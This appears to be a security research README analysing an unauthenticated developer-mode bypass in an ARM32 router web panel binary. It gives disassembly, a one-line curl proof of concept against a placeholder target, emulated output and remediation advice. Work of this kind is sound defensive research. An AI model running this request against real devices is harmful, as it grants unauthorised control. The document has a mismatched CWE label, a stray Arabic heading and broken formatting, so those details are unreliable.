Markdown
# ARM32 Reverse Engineering: Router Web Panel Logic Flaw & Bypass

This repository contains a detailed reverse engineering analysis and simulation of a critical logic flaw discovered in an ARM32 compiled binary (`router-web-panel.elf`). The flaw allows an unauthenticated attacker to trigger a development mode flag dynamic override in memory due to a custom input parsing loop that lacks proper access control validation.

---

## 🔍 Vulnerability Overview

- **Target Architecture:** ARM 32-bit (Little Endian)
- **Vulnerability Type:** CWE-425: Express Request Handling Logic Flaw / Insecure Direct Object Reference (IDOR)
- **Impact:** Privilege Escalation & Memory State Tampering (`dev_mode_enabled` configuration override)
- **Root Cause:** A custom, manual loop utilizing `qs_strncmp` and `strcspn` to split key-value HTTP body parameters (`devMode=1`) without checking session token or user privileges.

---

## 🛠️ Static Analysis & Assembly Breakdown

### 1. Entry Point: The Vulnerable Request Handler
The server routes requests directed to `/devices/update` through the `devices_update_handler` function located at `0x69834`. Instead of leveraging standard, framework-secured parameter extractors, it uses a custom scanning loop:

```assembly
698ac: e3a06000        mov     r6, #0
698b0: e5b84004        ldr     r4, [r8, #4]!
698c0: eb0006bf        bl      6b3c4 <_ZN4crow10qs_strncmpEPKcS1_j>
The binary extracts values by looking for the = delimiter (ASCII 0x3d / 61):

مقتطف الرمز
698cc: e59f13f8        ldr     r1, [pc, #1016] @ 69ccc
698d4: ebfeb0ed        bl      15c90 <strcspn@plt>
698d8: e7d43000        ldrb    r3, [r4, r0]
698e0: e353003d        cmp     r3, #61 @ 0x3d
2. The Core Exploit Hook: Memory Flag Tampering
Once devMode parameter evaluation finishes, the execution drops directly into enable_dev_mode (0x1f958) without an authentication layer.

The function references the global device configuration instance base pointer at address 0x85600. It then alters the memory byte at offset 84 (0x85654) to declare that developer options are active:


1fabc: e3a03001        mov     r3, #1
1fac4: e5c73054        strb    r3, [r7, #84]  @ 0x54 Offset inside global configuration
Literal pools verification (0x1fc98) confirmed the logging strings used during execution:

Plaintext
[+] Literal Pool 0x1fc98 -> Pointer: 0x76534 -> String: 'Enabling; Previous Dev Mode: '
🚀 Exploit Validation Scenario (PoC)
An attacker can execute a blind HTTP POST request containing the crafted body parameter to successfully flip the memory flag without needing administrative credentials:

Bash
curl -X POST http://<target_ip>:8080/devices/update -d "devMode=1"
Simulation Output Proof
Below is the trace proving successful modification using our behavior-accurate emulation script:

Plaintext
=== STARTING ROUTER LOGIC SIMULATION ===
Initial Router Dev Mode State: 0

[-] Scenario 1: Sending normal update request...
[+] Triggered: <_Z22devices_update_handlerRKN4crow7requestE>:
    -> Parsing body parameters: 'deviceName=LivingRoomRouter'
    -> Status Text Returned: 'Dev Mode Not Enabled'

[-] Scenario 2: Sending the discovered bypass payload...
[+] Triggered: <_Z22devices_update_handlerRKN4crow7requestE>:
    -> Parsing body parameters: 'devMode=1'
    -> Match Found for Key: 'devMode' (qs_strncmp success)
    -> Extracted Value after '=': '1'
    -> [CRITICAL] No Session/Authorization check found before dispatching!

[+] Inside: <_Z15enable_dev_modeB5cxx11v>:
    -> Printing Log: 'Enabling; Previous Dev Mode: 0'
    -> [MEMORY WRITE] Wrote value 1 to Address: 0x85654
    -> Success String Generated: 'dev_mode_enabled'

=== FINAL VERIFICATION ===
HTTP Response Received:
HTTP/1.1 200 OK
{"status":"dev_mode_enabled"}

Final Router Dev Mode State in Memory: 1
[SUCCESS] Exploit Proven Succeeded via Static Logic Mapping!
🔒 Remediation Recommendations
Enforce Role-Based Access Control (RBAC): Inject an authentication verification middleware or assertion block immediately at the function prologue of devices_update_handler prior to parsing properties.

Framework-Level Parsing: Avoid implementing raw character/string pointer parsing algorithms (strcspn). Instead, enforce the 
built-in, sanitized JSON/Query parsers native to the Crow C++ web framework.


## ⚠️ Disclaimer

This repository is created for educational, research, and awareness purposes only. The analysis, code simulation, and documentation provided herein are intended to help developers understand common embedded systems logic flaws and secure their implementations. 

The author does not condone, promote, or encourage any form of unauthorized access or malicious exploitation of systems. Utilizing this information to target production networks or hardware without prior explicit permission from the asset owner is strictly illegal. The author accepts no liability for any damage or misuse caused by the information in this repository.
